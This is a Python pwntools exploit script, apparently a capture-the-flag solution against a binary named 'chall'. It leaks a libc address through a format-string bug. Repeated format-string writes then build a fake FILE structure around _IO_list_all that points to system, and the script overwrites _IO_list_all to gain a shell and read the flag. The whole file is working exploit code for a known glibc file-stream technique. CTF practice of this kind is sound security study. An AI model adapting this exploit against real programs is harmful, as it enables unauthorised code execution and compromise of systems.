#!/usr/bin/env python3

from pwn import *

TARGET = './chall'
# HOST = '18.142.213.62'
HOST = 'localhost'
PORT = 9051

elf = ELF(TARGET)
libc = ELF('./libc.so.6', checksec=False)

context.arch = 'amd64'
gdb_script = f"""
  b *main
  c
  c
"""
# context.log_level = 'DEBUG'

if args.GDB:
  context.terminal = [
    'wt.exe', '-w', '0', 'new-tab', '--', 'bash', '-lc'
  ]
  p = gdb.debug(TARGET, gdbscript=gdb_script)
elif not args.REMOTE:
  p = process(TARGET)
else:
  p = remote(HOST, PORT)

# ===================================== #

# -- leak libc
p.sendlineafter(b'> ', b'%25$p,')
libc.address = int(p.recvuntil(b',')[:-1].decode(), 16) - 0x2a1ca
ila = libc.sym['_IO_list_all']
fake_file = ila + 0x240
print(f"libc base   : {libc.address:#x}")
print(f"_IO_list_all: {ila:#x}")

# -- FSOP
# -- fake file
pay = fmtstr_payload(6, {fake_file:0x3b68732020})
p.sendlineafter(b'> ', pay)

pay = fmtstr_payload(6, {fake_file+0x28:0x1})
p.sendlineafter(b'> ', pay)

pay = fmtstr_payload(6, {fake_file+0x58:libc.sym.system})
p.sendlineafter(b'> ', pay)

pay = fmtstr_payload(6, {fake_file+0x88:ila+0x10})
p.sendlineafter(b'> ', pay)

pay = fmtstr_payload(6, {fake_file+0xa0:fake_file})
p.sendlineafter(b'> ', pay)

pay = fmtstr_payload(6, {fake_file+0xd8:libc.sym['_IO_wfile_jumps']})
p.sendlineafter(b'> ', pay)

pay = fmtstr_payload(6, {fake_file+0xe0:fake_file-0x10})
p.sendlineafter(b'> ', pay)

# -- ovwt _IO_list_all with fake_file
pay = fmtstr_payload(6, {ila:fake_file})
p.sendlineafter(b'> ', pay)

# -- shell
p.sendlineafter(b'> ', b'quit')
sleep(0.25)
p.sendline(b'cat flag*')

p.interactive()
